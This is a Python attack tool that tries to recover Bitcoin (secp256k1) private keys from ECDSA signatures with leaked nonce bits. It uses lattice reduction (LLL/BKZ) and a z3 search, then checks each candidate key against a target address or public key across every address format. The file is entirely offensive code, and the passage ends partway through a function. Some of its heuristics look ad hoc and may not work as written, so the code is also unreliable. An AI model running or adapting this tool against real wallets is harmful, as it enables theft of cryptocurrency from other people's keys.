#!/usr/bin/env python3
# -*- coding: utf-8 -*-

"""
ECDSA HNP Solver - Research Grade (Unified + Linear Math)
نظام متقدم لاستغلال تسريب الـ Nonce (k) باستخدام Lattice Reduction.
"""

import sys
import itertools
import collections
import json
import re
import logging
import hashlib
import time
import math
from decimal import Decimal, getcontext
getcontext().prec = 100
import random
from dataclasses import dataclass
from typing import List, Tuple, Optional, Dict
from functools import lru_cache
import multiprocessing
from concurrent.futures import ThreadPoolExecutor, as_completed
from multiprocessing import Pool, cpu_count

# High-performance math
from fpylll import IntegerMatrix, LLL, BKZ, GSO, FPLLL
from fpylll.algorithms.bkz2 import BKZReduction
import gmpy2
import numpy as np

# SMT Solver
from z3 import Solver, BitVec, sat, And, Or, Not

# ECDSA
import ecdsa
from ecdsa.curves import SECP256k1

# --- إعدادات التسجيل ---
logging.basicConfig(level=logging.INFO, format='%(asctime)s - [%(levelname)s] - %(message)s')
logger = logging.getLogger("HNP_SOLVER")

# --- ثوابت المنحنى (secp256k1) ---
curve = SECP256k1
N = curve.order
FULL_MASK = (1 << 256) - 1

# 1️⃣ تعديل Signature Dataclass
@dataclass
class Signature:
    r: int
    s: int
    z: int
    id: int
    digest: bytes = None
    raw_signature: bytes = None

# 2️⃣ إضافة مرحلة تحضير التواقيع
def prepare_signatures(signatures: List[Signature]):
    for sig in signatures:
        try:
            sig.digest = sig.z.to_bytes(32, "big")
            sig.raw_signature = sig.r.to_bytes(32, "big") + sig.s.to_bytes(32, "big")
        except OverflowError:
            sig.digest = sig.z.to_bytes((sig.z.bit_length() + 7) // 8 or 1, "big")
            sig.raw_signature = sig.r.to_bytes((sig.r.bit_length() + 7) // 8 or 1, "big") + sig.s.to_bytes((sig.s.bit_length() + 7) // 8 or 1, "big")

# 3️⃣ KeyVerifier
class KeyVerifier:
    def __init__(self, target_address=None, target_pubkeys=None):
        self.target_address = target_address
        self.target_pubkeys = target_pubkeys if target_pubkeys else set()
        self._confidence_scores = {}
        self._derived_d_candidates = {}
        self._address_cache = {}

    def check_key(self, priv_int, sig=None, full_k=None):
        if priv_int <= 0 or priv_int >= N:
            return False
        score = self._confidence_scores.get(priv_int, 0)
        try:
            sk = ecdsa.SigningKey.from_secret_exponent(priv_int, curve=ecdsa.SECP256k1)
            vk = sk.verifying_key
            pub_compressed = vk.to_string(encoding="compressed").hex()
            if self.target_pubkeys and pub_compressed in self.target_pubkeys:
                score += 100
            if self.target_address:
                if priv_int not in self._address_cache:
                    self._address_cache[priv_int] = MathUtils.privkey_to_addresses(priv_int)
                result = self._address_cache[priv_int]
                flat = set()
                def collect(o):
                    if isinstance(o, dict):
                        for v in o.values(): collect(v)
                    elif isinstance(o, (list, tuple, set)):
                        for v in o: collect(v)
                    elif isinstance(o, str):
                        flat.add(o)
                collect(result)
                if self.target_address in flat:
                    score += 80
            if sig is not None and sig.raw_signature and sig.digest:
                if len(sig.raw_signature) == 64:
                    try:
                        vk.verify_digest(sig.raw_signature, sig.digest, sigdecode=ecdsa.util.sigdecode_string)
                        score += 60
                    except Exception:
                        pass
            if sig and full_k:
                try:
                    r_inv = MathUtils.inverse_mod(sig.r, N)
                    derived_d = ((sig.s * full_k - sig.z) * r_inv) % N
                    if derived_d == priv_int:
                        self._derived_d_candidates.setdefault(priv_int, set())
                        self._derived_d_candidates[priv_int].add(sig.r)
                        confirmations = len(self._derived_d_candidates[priv_int])
                        score += 40 * confirmations
                except Exception:
                    pass
        except Exception:
            pass
        self._confidence_scores[priv_int] = score
        return score >= 80

    @staticmethod
    def _k_from_d(d, r, s, z, N_val):
        try:
            inv_s = pow(s, -1, N_val)
            return (z * inv_s + d * r * inv_s) % N_val
        except Exception:
            return None

# MathUtils
class MathUtils:
    @staticmethod
    def inverse_mod(a, m):
        return int(gmpy2.invert(a, m))
    @staticmethod
    def compute_known_k(signature, mask):
        inv_s = MathUtils.inverse_mod(signature.s, N)
        t = (signature.z * inv_s) % N
        return t & mask

    @staticmethod
    def get_shared_mask(signatures):
        if not signatures:
            return 0, 0, 0
        HALF_N = N >> 1
        def normalize_s(s):
            s %= N
            return s if s <= HALF_N else N - s
        def inv(x):
            return pow(x, -1, N)
        def norm(x):
            return x % N
        def to_centered(x):
            x %= N
            return x - N if x > HALF_N else x
        def fix(x):
            return x & FULL_MASK
        def sim(a, b):
            return (~(a ^ b)) & FULL_MASK
        def compute(sig):
            s = normalize_s(sig.s)
            i = inv(s)
            u = fix(to_centered(norm(sig.r * i)))
            t = fix(to_centered(norm(sig.z * i)))
            t_raw = norm(sig.z * i)
            return u, t, t_raw
        data = [compute(s) for s in signatures]
        score = [0] * 256
        bit_value = [0] * 256
        n = len(data)
        for i in range(n):
            u1, t1, t1_raw = data[i]
            for j in range(i + 1, n):
                u2, t2, _ = data[j]
                same_pos = sim(u1, u2) & sim(t1, t2)
                u2n = fix(norm(-u2))
                t2n = fix(norm(-t2))
                same_neg = sim(u1, u2n) & sim(t1, t2n)
                for k in range(256):
                    bit = 1 << k
                    pos = same_pos & bit
                    neg = same_neg & bit
                    if k < 64:
                        w = 1
                    elif k < 192:
                        w = 2
                    else:
                        w = 1
                    if pos:
                        score[k] += 2 * w
                        if t1_raw & bit:
                            bit_value[k] += 1
                        else:
                            bit_value[k] -= 1
                    if neg:
                        score[k] += 2 * w
                        if (-t1_raw) & bit:
                            bit_value[k] += 1
                        else:
                            bit_value[k] -= 1
        final_mask = 0
        known_val = 0
        threshold = len(signatures)
        for i in range(256):
            if score[i] >= threshold:
                final_mask |= (1 << i)
                if bit_value[i] > 0:
                    known_val |= (1 << i)
        return final_mask, known_val, final_mask.bit_count()

    @staticmethod
    @lru_cache(maxsize=4096)
    def privkey_to_addresses(priv_int, other_pubkeys=None):
        if isinstance(other_pubkeys, (list, set)):
            other_pubkeys = tuple(other_pubkeys)
        try:
            if priv_int <= 0 or priv_int >= N:
                return []
            sk = ecdsa.SigningKey.from_secret_exponent(priv_int, curve=ecdsa.SECP256k1)
            vk = sk.verifying_key
            pub_uncompressed = b'\x04' + vk.to_string()
            pub_compressed = vk.to_string(encoding="compressed")
            x_only_pub = pub_compressed[1:]
            def sha256(x): return hashlib.sha256(x).digest()
            def hash160(x): return hashlib.new('ripemd160', sha256(x)).digest()
            ALPHABET = "123456789ABCDEFGHJKLMNPQRSTUVWXYZabcdefghijkmnopqrstuvwxyz"
            def base58check(version, payload):
                data = version + payload
                checksum = sha256(sha256(data))[:4]
                val = int.from_bytes(data + checksum, 'big')
                res = ""
                while val > 0:
                    val, mod = divmod(val, 58)
                    res = ALPHABET[mod] + res
                pad = 0
                for b in data:
                    if b == 0: pad += 1
                    else: break
                return "1"*pad + res
            CHARSET = "qpzry9x8gf2tvdw0s3jn54khce6mua7l"
            def convertbits(data, frombits, tobits):
                acc = bits = 0
                ret = []
                maxv = (1 << tobits) - 1
                for value in data:
                    acc = (acc << frombits) | value
                    bits += frombits
                    while bits >= tobits:
                        bits -= tobits
                        ret.append((acc >> bits) & maxv)
                if bits:
                    ret.append((acc << (tobits - bits)) & maxv)
                return ret
            def bech32_polymod(values):
                GEN = [0x3b6a57b2,0x26508e6d,0x1ea119fa,0x3d4233dd,0x2a1462b3]
                chk = 1
                for v in values:
                    b = chk >> 25
                    chk = ((chk & 0x1ffffff) << 5) ^ v
                    for i in range(5):
                        chk ^= GEN[i] if ((b >> i) & 1) else 0
                return chk
            def bech32_encode(hrp, witver, prog, spec="bech32"):
                data = [witver] + convertbits(prog, 8, 5)
                hrp_expand = [ord(x)>>5 for x in hrp] + [0] + [ord(x)&31 for x in hrp]
                const = 1 if spec=="bech32" else 0x2bc830a3
                values = hrp_expand + data + [0]*6
                polymod = bech32_polymod(values) ^ const
                checksum = [(polymod >> 5*(5-i)) & 31 for i in range(6)]
                return hrp + "1" + "".join([CHARSET[d] for d in data + checksum])
            p2pkh_uncomp_bytes = hash160(pub_uncompressed)
            p2pkh_uncomp = base58check(b'\x00', p2pkh_uncomp_bytes)
            p2pkh_comp_bytes = hash160(pub_compressed)
            p2pkh_comp = base58check(b'\x00', p2pkh_comp_bytes)
            redeem_p2wpkh = b'\x00\x14' + p2pkh_comp_bytes
            p2sh_p2wpkh_bytes = hash160(redeem_p2wpkh)
            p2sh_p2wpkh = base58check(b'\x05', p2sh_p2wpkh_bytes)
            p2wpkh = bech32_encode("bc", 0, p2pkh_comp_bytes, "bech32")
            p2tr = bech32_encode("bc", 1, x_only_pub, "bech32m")
            all_pubkeys = [pub_compressed]
            if other_pubkeys:
                all_pubkeys.extend(other_pubkeys)
            all_pubkeys = all_pubkeys[:15]
            all_pubkeys.sort()
            multisig_addresses = {}
            n = len(all_pubkeys)
            for curr_m in range(1, n+1):
                redeem_script_multisig = bytes([0x50+curr_m])
                for pk in all_pubkeys:
                    redeem_script_multisig += bytes([len(pk)]) + pk
                redeem_script_multisig += bytes([0x50+n]) + b'\xae'
                p2sh_bytes = hash160(redeem_script_multisig)
                p2sh_addr = base58check(b'\x05', p2sh_bytes)
                p2wsh_addr = bech32_encode("bc", 0, sha256(redeem_script_multisig), "bech32")
                p2sh_p2wsh_bytes = hash160(b'\x00\x20'+sha256(redeem_script_multisig))
                p2sh_p2wsh_addr = base58check(b'\x05', p2sh_p2wsh_bytes)
                multisig_addresses[f"M{curr_m}_OF_N{n}"] = {
                    "P2SH": {"base58": p2sh_addr, "hex": p2sh_bytes.hex(), "bytes": p2sh_bytes},
                    "P2WSH": {"bech32": p2wsh_addr, "hex": sha256(redeem_script_multisig).hex(), "bytes": sha256(redeem_script_multisig)},
                    "P2SH_P2WSH": {"base58": p2sh_p2wsh_addr, "hex": p2sh_p2wsh_bytes.hex(), "bytes": p2sh_p2wsh_bytes}
                }
            result = {
                "P2PKH_UNCOMPRESSED": {"base58": p2pkh_uncomp, "hex": p2pkh_uncomp_bytes.hex(), "bytes": p2pkh_uncomp_bytes},
                "P2PKH_COMPRESSED": {"base58": p2pkh_comp, "hex": p2pkh_comp_bytes.hex(), "bytes": p2pkh_comp_bytes},
                "P2SH_P2WPKH": {"base58": p2sh_p2wpkh, "hex": p2sh_p2wpkh_bytes.hex(), "bytes": p2sh_p2wpkh_bytes},
                "P2WPKH": {"bech32": p2wpkh, "hex": p2pkh_comp_bytes.hex(), "bytes": p2pkh_comp_bytes},
                "MULTISIG": multisig_addresses,
                "P2TR_TAPROOT": {"bech32m": p2tr, "hex": x_only_pub.hex(), "bytes": x_only_pub}
            }
            return result
        except Exception:
            return []

class LeakageAnalyzer:
    def __init__(self, signatures: List[Signature]):
        self.signatures = signatures
    def detect_bias(self):
        candidates = []
        sorted_sigs = sorted(self.signatures, key=lambda x: x.r)
        min_bits_threshold = 101 if len(self.signatures) < 10 else 100
        for i in range(len(sorted_sigs)-1):
            s1 = sorted_sigs[i]
            current_cluster = [s1]
            mask, known_val, bits = MathUtils.get_shared_mask([s1, sorted_sigs[i+1]])
            if bits < min_bits_threshold:
                continue
            current_cluster.append(sorted_sigs[i+1])
            for j in range(i+2, min(i+15, len(sorted_sigs))):
                sj = sorted_sigs[j]
                new_mask, _, new_bits = MathUtils.get_shared_mask(current_cluster + [sj])
                if new_bits >= bits - 5:
                    current_cluster.append(sj)
                    bits = new_bits
                    mask = new_mask
            if len(current_cluster) >= 2:
                score = bits * (len(current_cluster) ** 1.5)
                candidates.append({
                    "cluster": current_cluster,
                    "bits": bits,
                    "mask": mask,
                    "known_val": known_val,
                    "score": score
                })
        candidates.sort(key=lambda x: x['score'], reverse=True)
        unique_candidates = []
        seen_ids = set()
        for cand in candidates:
            c_id = tuple(sorted(s.id for s in cand['cluster']))
            if c_id not in seen_ids:
                seen_ids.add(c_id)
                unique_candidates.append(cand)
        return unique_candidates[:10]

# =====================================================================
# GLOBAL WORKERS FOR MULTIPROCESSING (Fix for PicklingError)
# =====================================================================
def global_smt_scan_with_d(short_vectors, bound_val, Mdual, dim, pair_equations, known_k_val, mask, N_val, cluster, verifier):
    d_var = BitVec('d', 512)
    solver = Solver()
    # المعادلات الأساسية لكل زوج
    for idx, (u1, t1, u2, t2) in enumerate(pair_equations):
        solver.add(((u1 + t1 * d_var) ^ known_k_val) & mask == 0)
        solver.add(((u2 + t2 * d_var) ^ known_k_val) & mask == 0)
    solver.add(d_var > 0, d_var < N_val)
    candidate_ranges = []
    for v in short_vectors:
        try:
            if len(v) > 3:
                lower_bound = abs(int(v[3]))
                upper_bound = lower_bound + max(1000, (bound_val // 8))
                candidate_ranges.append(And(d_var >= lower_bound, d_var <= upper_bound))
        except Exception:
            pass
    if Mdual is not None:
        try:
            dual_vectors = [Mdual.row(i) for i in range(min(dim, 6))]
            for v in dual_vectors:
                try:
                    if len(v) > 3:
                        lower_bound = abs(int(v[3]))
                        upper_bound = lower_bound + max(1000, (bound_val // 8))
                        candidate_ranges.append(And(d_var >= lower_bound, d_var <= upper_bound))
                except Exception:
                    pass
        except Exception:
            pass
    if candidate_ranges:
        solver.add(Or(*candidate_ranges))
    if solver.check() == sat:
        model = solver.model()
        if model[d_var] is not None:
            d_val = model[d_var].as_long()
            for off in range(500):
                for cand in [(d_val + off) % N_val, (d_val - off) % N_val]:
                    if all(verifier.check_key(cand, sig=s, full_k=None) for s in cluster):
                        return cand
    return None

def global_process_dim_embedding(args):
    dim, embedding_id, bound_val, state = args
    N_val, known_bits, known_k_val, pair_equations, mask, cluster, verifier = state
    import math, random
    from fpylll import IntegerMatrix, BKZ
    def gsa_delta(beta): return (beta / (2 * math.pi * math.e)) ** (1 / (2 * beta))
    def ut_delta(beta): return (beta / (2 * math.pi * math.e)) ** (1 / (2 * (beta - 1)))
    def cn11_delta(beta):
        b = max(2, float(beta))
        return ((b / (2 * math.pi * math.e)) ** (1 / (2 * (b - 1)))) * ((math.pi * b) ** (1 / (2 * b)))
    def dm_delta(beta): return cn11_delta(beta) * (1 + 1.0 / (beta + 1))
    def dual_hkz_delta(beta): return cn11_delta(beta) ** (beta / (beta - 1))
    def randomized_delta(beta): return random.gauss(cn11_delta(beta), cn11_delta(beta) * (0.02 + 0.25 / beta))
    def sieve_delta(beta): return ((beta / (2 * math.pi * math.e)) ** (1 / (2 * beta))) * (2 ** (0.32 / beta))
    def lattice_skew_factor(dim, bound):
        r = math.log(bound + 2) / max(dim, 1)
        return 1.25 if r > 3 else 1.15 if r > 2 else 1.0
    def fused_delta(beta, dim, bound):
        skew = lattice_skew_factor(dim, bound)
        vals = [0.05 * gsa_delta(beta), 0.10 * ut_delta(beta), 0.25 * cn11_delta(beta), 0.15 * dm_delta(beta), 0.20 * dual_hkz_delta(beta) * skew, 0.15 * randomized_delta(beta), 0.10 * sieve_delta(beta)]
        return sum(vals) / sum([0.05, 0.10, 0.25, 0.15, 0.20 * skew, 0.15, 0.10])
    def fused_expected_norm(beta, dim, detL, bound):
        delta = fused_delta(beta, dim, bound)
        return (delta ** (dim - 1)) * (detL ** (1.0 / dim))
    def fused_scale(bound_val, dim, beta):
        detL = N_val * (bound_val ** (dim - 1))
        pred = fused_expected_norm(beta, dim, detL, bound_val)
        return int(max(1, pred / max(bound_val, 1)))
    beta_guess = int(min(60, max(25, 0.8 * math.sqrt(dim * known_bits))))
    scale = fused_scale(bound_val, dim, beta_guess)
    rate_weight = int(scale * math.sqrt(dim))
    high = known_k_val + rate_weight
    low = known_k_val - bound_val
    max_pairs = max(1, (dim - 5) // 2)
    pair_equations = pair_equations[:max_pairs]
    M = IntegerMatrix(dim, dim)
    M[0, 0] = int(N_val * scale)
    row = 1
    for (u1, t1, u2, t2) in pair_equations:
        if row >= dim - 2:
            break
        delta_t = (t1 - t2) % N_val
        delta_u = (u2 - u1) % N_val
        M[row, 0] = int(delta_t * scale)
        M[row, row] = int(high)
        M[row, 3] = int(-scale)
        row += 1
        if row >= dim - 2:
            break
        M[row, 0] = int(delta_u * scale)
        M[row, row] = int(high)
        row += 1
    M[row, 0] = int([low, high, (low + high) // 2, known_k_val][embedding_id])
    M[row, row] = int(bound_val)
    for i in range(dim):
        if M[i, i] == 0:
            M[i, i] = int(rate_weight)
    bkz_schedule = [int(0.45 * dim), int(0.55 * dim), int(0.65 * dim), min(64, dim)]
    for block in bkz_schedule:
        BKZ.reduction(M, BKZ.Param(block_size=max(2, block), max_loops=200))
    try:
        Babai = M.LLL()
        short_vectors = [Babai.row(i) for i in range(min(dim, 8))]
    except Exception:
        short_vectors = []
    return global_smt_scan_with_d(short_vectors, bound_val, None, dim, pair_equations, known_k_val, mask, N_val, cluster, verifier)
# =====================================================================

class LatticeSolver:
    def __init__(self, target_address=None, target_pubkeys=None):
        self.target_address = target_address
        self.target_pubkeys = target_pubkeys if target_pubkeys else set()
        self.verifier = KeyVerifier(target_address, target_pubkeys)
        self._confidence_scores = {}
        self._derived_d_candidates = {}
        self._address_cache = {}
        self.multi_masks = []
        self.multi_knowns = []

    def verify_linear(self, d_cand, sig: Signature, known_k):
        lhs = (sig.s * known_k - sig.z) % N
        rhs = (d_cand * sig.r) % N
        return lhs == rhs

    def check_key(self, priv_int, sig=None, full_k=None):
        try:
            score = self._confidence_scores.get(priv_int, 0)
            sk = ecdsa.SigningKey.from_secret_exponent(priv_int, curve=ecdsa.SECP256k1)
            vk = sk.verifying_key
            pub_compressed = vk.to_string(encoding="compressed").hex()
            if getattr(self, "target_pubkeys", None):
                if pub_compressed in self.target_pubkeys:
                    return True
            if getattr(self, "target_address", None):
                if priv_int not in self._address_cache:
                    self._address_cache[priv_int] = MathUtils.privkey_to_addresses(priv_int)
                result = self._address_cache[priv_int]
                flat = set()
                def collect(o):
                    if isinstance(o, dict):
                        for v in o.values(): collect(v)
                    elif isinstance(o, (list, tuple, set)):
                        for v in o: collect(v)
                    elif isinstance(o, str):
                        flat.add(o)
                collect(result)
                if self.target_address in flat:
                    score += 80
            if sig is not None and hasattr(sig, 'raw_signature') and sig.raw_signature and hasattr(sig, 'digest') and sig.digest:
                if len(sig.raw_signature) == 64:
                    try:
                        vk.verify_digest(sig.raw_signature, sig.digest, sigdecode=ecdsa.util.sigdecode_string)
                        score += 50
                    except Exception:
                        pass
            if sig and full_k:
                r_inv = MathUtils.inverse_mod(sig.r, N)
                derived_d = ((sig.s * full_k - sig.z) * r_inv) % N
                if derived_d == priv_int:
                    self._derived_d_candidates.setdefault(priv_int, set())
                    self._derived_d_candidates[priv_int].add(sig.r)
                    confirmations = len(self._derived_d_candidates[priv_int])
                    score += 40 * confirmations
            self._confidence_scores[priv_int] = score
            return score >= 80
        except Exception:
            return False

    @staticmethod
    def mask_to_error_bound(mask):
        unknown_bits = 256 - bin(mask).count("1")
        if unknown_bits <= 0:
            return 1
        return 2 ** ((unknown_bits // 2) + 8)

    @staticmethod
    def find_best_bound(base_bound, test_func, max_extra_bits=32, step=8):
        best_bound = base_bound
        best_score = 0
        for extra_bits in range(0, max_extra_bits + 1, step):
            bound = base_bound << extra_bits
            score = test_func(bound)
            if isinstance(score, bool):
                score = 1 if score else 0
            if score > best_score:
                best_score = score
                best_bound = bound
            else:
                break
        return best_bound

    @staticmethod
    def compute_best_bound(base_bound, A, B, N_val, dim, use_bkz=True):
        delta = 1.005 if use_bkz else 1.0219
        best_bound = base_bound
        for extra_bits in [0, 8, 16, 24, 32]:
            bound = base_bound << extra_bits
            det_estimate = N_val * bound
            det_root = det_estimate ** (1 / dim)
            predicted_shortest = (delta ** ((dim - 1) / 4)) * det_root
            if bound < predicted_shortest:
                best_bound = bound
            else:
                break
        return best_bound

    def extract_bit_gaps(self, mask: int) -> List[Dict[str, int]]:
        binary_mask = bin(mask)[2:].zfill(256)
        gaps = []
        current_gap_len = 0
        reversed_mask = binary_mask[::-1]
        for i, bit in enumerate(reversed_mask):
            if bit == '0':
                current_gap_len += 1
            else:
                if current_gap_len > 0:
                    shift = i - current_gap_len
                    gaps.append({"length": current_gap_len, "shift": shift, "bound": 2 ** current_gap_len})
                    current_gap_len = 0
        if current_gap_len > 0:
            shift = 256 - current_gap_len
            gaps.append({"length": current_gap_len, "shift": shift, "bound": 2 ** current_gap_len})
        return gaps

    def generate_gap_bounds(self, gaps: List[Dict[str, int]]) -> List[int]:
        max_gap = max(g["length"] for g in gaps) if gaps else 256
        base_bound = 2 ** max_gap
        return [base_bound, base_bound // 2, base_bound * 2]

    def shuffle_matrix_rows(self, M):
        rows = [M.row(i) for i in range(M.nrows)]
        random.shuffle(rows)
        for i, row in enumerate(rows):
            M[i] = row

    def SpectreKey(self, cluster, mask, known_k_val):
        from itertools import combinations
        if hasattr(self, "multi_masks") and hasattr(self, "multi_knowns"):
            masks = [mask] + self.multi_masks
            knowns = [known_k_val] + self.multi_knowns
            bit_scores = [0] * 256
            bit_counts = [0] * 256
            for m, k in zip(masks, knowns):
                for i in range(256):
                    if (m >> i) & 1:
                        bit_counts[i] += 1
                        bit_scores[i] += (1 if (k >> i) & 1 else -1)
            fused_mask = fused_known = 0
            for i in range(256):
                if bit_counts[i] > 0:
                    fused_mask |= (1 << i)
                    if bit_scores[i] > 0:
                        fused_known |= (1 << i)
            mask = fused_mask
            known_k_val = fused_known

        def gsa_delta(beta): return (beta / (2 * math.pi * math.e)) ** (1 / (2 * beta))
        def ut_delta(beta): return (beta / (2 * math.pi * math.e)) ** (1 / (2 * (beta - 1)))
        def cn11_delta(beta):
            return ((max(2, float(beta)) / (2 * math.pi * math.e)) ** (1 / (2 * (max(2, float(beta)) - 1)))) * ((math.pi * max(2, float(beta))) ** (1 / (2 * max(2, float(beta)))))
        def dm_delta(beta): return cn11_delta(beta) * (1 + 1.0 / (beta + 1))
        def dual_hkz_delta(beta): return cn11_delta(beta) ** (beta / (beta - 1))
        def randomized_delta(beta): return random.gauss(cn11_delta(beta), cn11_delta(beta) * (0.02 + 0.25 / beta))
        def sieve_delta(beta): return ((beta / (2 * math.pi * math.e)) ** (1 / (2 * beta))) * (2 ** (0.32 / beta))
        def lattice_skew_factor(dim, bound):
            r = math.log(bound + 2) / max(dim, 1)
            return 1.25 if r > 3 else 1.15 if r > 2 else 1.0
        def fused_delta(beta, dim, bound):
            skew = lattice_skew_factor(dim, bound)
            vals = [0.05 * gsa_delta(beta), 0.10 * ut_delta(beta), 0.25 * cn11_delta(beta), 0.15 * dm_delta(beta), 0.20 * dual_hkz_delta(beta) * skew, 0.15 * randomized_delta(beta), 0.10 * sieve_delta(beta)]
            return sum(vals) / sum([0.05, 0.10, 0.25, 0.15, 0.20 * skew, 0.15, 0.10])
        def fused_expected_norm(beta, dim, detL, bound):
            delta = fused_delta(beta, dim, bound)
            return (delta ** (dim - 1)) * (detL ** (1.0 / dim))
        def fused_scale(bound_val, dim, beta):
            detL = N * (bound_val ** (dim - 1))
            pred = fused_expected_norm(beta, dim, detL, bound_val)
            return int(max(1, pred / max(bound_val, 1)))

        def low_s_normalize(s, N_val): return s if s <= N_val // 2 else N_val - s
        def safe_inverse(s, N_val):
            inv = pow(s, -1, N_val)
            if (s * inv) % N_val != 1: raise ValueError("Bad modular inverse")
            return inv
        def fixed256(x): return x & FULL_MASK
        def centered(x, N_val):
            x %= N_val
            return x - N_val if x > N_val // 2 else x
        def det_mod(x, N_val): return x % N_val
        def best_sign_match(k, mask, known):
            k1 = fixed256(k)
            k2 = fixed256(-k)
            return k1 if bin((k1 & mask) ^ known).count("1") <= bin((k2 & mask) ^ known).count("1") else k2

        segments = self.extract_bit_gaps(mask)
        total_known_bits = sum(seg["length"] for seg in segments)
        def gap_soft_match(k, known, segments, threshold=0.7):
            score = 0
            for seg in segments:
                pos = seg["shift"]
                length = seg["length"]
                seg_mask = ((1 << length) - 1) << pos
                kb = (k & seg_mask) >> pos
                nb = (known & seg_mask) >> pos
                score += length - bin(kb ^ nb).count("1")
            return score >= int(threshold * total_known_bits)

        mask = fixed256(mask)
        if mask == 0: return None
        known_k_val = fixed256(known_k_val)
        if len(cluster) < 2:
            return None
        pairs = list(combinations(cluster, 2))
        pair_equations = []
        for (sigA, sigB) in pairs:
            r1, s1v, z1 = sigA.r, sigA.s, sigA.z
            r2, s2v, z2 = sigB.r, sigB.s, sigB.z
            s1v = low_s_normalize(s1v, N)
            s2v = low_s_normalize(s2v, N)
            inv_s1 = safe_inverse(s1v, N)
            inv_s2 = safe_inverse(s2v, N)
            u1 = centered(det_mod(z1 * inv_s1, N), N)
            t1 = centered(det_mod(r1 * inv_s1, N), N)
            u2 = centered(det_mod(z2 * inv_s2, N), N)
            t2 = centered(det_mod(r2 * inv_s2, N), N)
            pair_equations.append((u1, t1, u2, t2))

        total_bits = 256
        known_bits = bin(mask).count("1")
        bounds_list = self.generate_gap_bounds(segments)
        def universal_dims(known_bits):
            core_start = max(48, int(known_bits * 0.6))
            core_end   = min(246, int(known_bits * 1.15))
            dense = range(core_start, core_end, 8)
            wide  = range(48, 246, 16)
            anchors = [64, 80, 96, 112, 128, 144, 160, 176, 192, 208, 224, 240, 246]
            return sorted(set(dense) | set(wide) | set(anchors))
        dims = universal_dims(known_bits)

        # إعداد المهام
        tasks = []
        state = (N, known_bits, known_k_val, pair_equations, mask, cluster, self.verifier)
        for bound_val in bounds_list:
            if bound_val < (1 << (256 - known_bits)): continue
            for dim in dims:
                for embedding_id in range(4):
                    tasks.append((dim, embedding_id, bound_val, state))
        if not tasks: return None
        workers = max(1, min(cpu_count(), len(tasks)))
        with Pool(workers) as pool:
            results = pool.map(global_process_dim_embedding, tasks)
        for res in results:
            if res: return res
        return None

    def solve_two_signatures_unified(self, cluster, mask, known_k_val):
        s1, s2 = cluster
        inv1 = MathUtils.inverse_mod(s1.s, N)
        inv2 = MathUtils.inverse_mod(s2.s, N)
        u1 = (s1.r * inv1) % N
        u2 = (s2.r * inv2) % N
        t1 = (s1.z * inv1) % N
        t2 = (s2.z * inv2) % N
        delta_u = (u1 - u2) % N
        delta_t = (t1 - t2) % N
        A = delta_u
        B = (known_k_val - delta_t) % N
        if A == 0: return None
        unknown_bits = 256 - bin(mask).count('1')
        known_bits = 256 - unknown_bits
        base_bound = int((N ** 0.5) / (2 ** (known_bits / 2)))
        base_bound = max(1, base_bound)
        dim = 3
        for extra_bits in [0, 8, 16]:
            adjusted_base = base_bound << extra_bits
            bound = self.compute_best_bound(adjusted_base, A, B, N, dim)
            if delta_u.bit_length() < 128:
                M = IntegerMatrix(2, 2)
                M[0, 0] = int(N)
                M[0, 1] = 0
                M[1, 0] = int(A)
                M[1, 1] = int(bound)
            else:
                M = IntegerMatrix(3, 3)
                M[0, 0] = int(N)
                M[0, 1] = 0
                M[0, 2] = 0
                M[1, 0] = int(A)
                M[1, 1] = int(bound)
                M[1, 2] = 0
                M[2, 0] = int(B)
                M[2, 1] = 0
                M[2, 2] = 1
            G = GSO.Mat(M)
            G.update_gso()
            LLL.reduction(M)
            for i in range(M.nrows):
                e = int(M[i, -1] if M.ncols > 2 else M[i, 1])
                if abs(e) > bound:
                    continue
                try:
                    d_cand = ((B - e) * MathUtils.inverse_mod(A, N)) % N
                    if self.verifier.check_key(d_cand, sig=cluster[0], full_k=None):
                        return d_cand
                except Exception:
                    continue
        return None

    def solve_two_signatures_specialized(self, cluster, mask, known_k_val):
        s1, s2 = cluster
        inv1 = MathUtils.inverse_mod(s1.s, N)
        inv2 = MathUtils.inverse_mod(s2.s, N)
        u1 = (s1.r * inv1) % N
        u2 = (s2.r * inv2) % N
        t1 = (s1.z * inv1) % N
        t2 = (s2.z * inv2) % N
        delta_u = (u1 - u2) % N
        delta_t = (t1 - t2) % N
        unknown_bits = 256 - bin(mask).count("1")
        known_bits = 256 - unknown_bits
        base_bound = int((N ** 0.5) / (2 ** (known_bits / 2)))
        base_bound = max(1, base_bound)
        if mask & 1:
            shift_inv = MathUtils.inverse_mod(2 ** (256 - unknown_bits), N)
            delta_u = (delta_u * shift_inv) % N
            delta_t = (delta_t * shift_inv) % N
        elif mask >> (256 - unknown_bits) == (1 << unknown_bits) - 1:
            delta_u = delta_u >> (256 - unknown_bits)
            delta_t = delta_t >> (256 - unknown_bits)
        A = delta_u
        B = (known_k_val - delta_t) % N
        if A == 0: return None
        dim = 3
        for extra_bits in [0, 8, 16, 24]:
            adjusted_base = base_bound << extra_bits
            bound = self.compute_best_bound(adjusted_base, A, B, N, dim)
            if delta_u.bit_length() < 128:
                M = IntegerMatrix(2, 2)
                M[0, 0] = int(N); M[0, 1] = 0
                M[1, 0] = int(A); M[1, 1] = int(bound)
            elif delta_u.bit_length() < 200:
                M = IntegerMatrix(3, 3)
                M[0,0]=int(N); M[0,1]=0; M[0,2]=0
                M[1,0]=int(A); M[1,1]=int(bound); M[1,2]=0
                M[2,0]=int(B); M[2,1]=0; M[2,2]=1
            else:
                M = IntegerMatrix(4,4)
                M[0,0]=int(N); M[0,1]=0; M[0,2]=0; M[0,3]=0
                M[1,0]=int(A); M[1,1]=int(bound); M[1,2]=0; M[1,3]=0
                M[2,0]=int(B); M[2,1]=0; M[2,2]=1; M[2,3]=0
                M[3,0]=int((A*B)%N); M[3,1]=0; M[3,2]=0; M[3,3]=1
            G = GSO.Mat(M); G.update_gso(); LLL.reduction(M)
            for i in range(M.nrows):
                e = int(M[i, -1] if M.ncols > 2 else M[i, 1])
                if abs(e) > bound: continue
                try:
                    d_cand = ((B - e) * MathUtils.inverse_mod(A, N)) % N
                    if self.verifier.check_key(d_cand, sig=cluster[0], full_k=None):
                        return d_cand
                except Exception:
                    continue
        return None

    def solve_two_signatures_hybrid(self, cluster, mask, known_k_val):
        s1, s2 = cluster
        inv1 = MathUtils.inverse_mod(s1.s, N); inv2 = MathUtils.inverse_mod(s2.s, N)
        u1 = (s1.r * inv1) % N; u2 = (s2.r * inv2) % N
        t1 = (s1.z * inv1) % N; t2 = (s2.z * inv2) % N
        delta_u = (u1 - u2) % N; delta_t = (t1 - t2) % N
        unknown_bits = 256 - bin(mask).count("1")
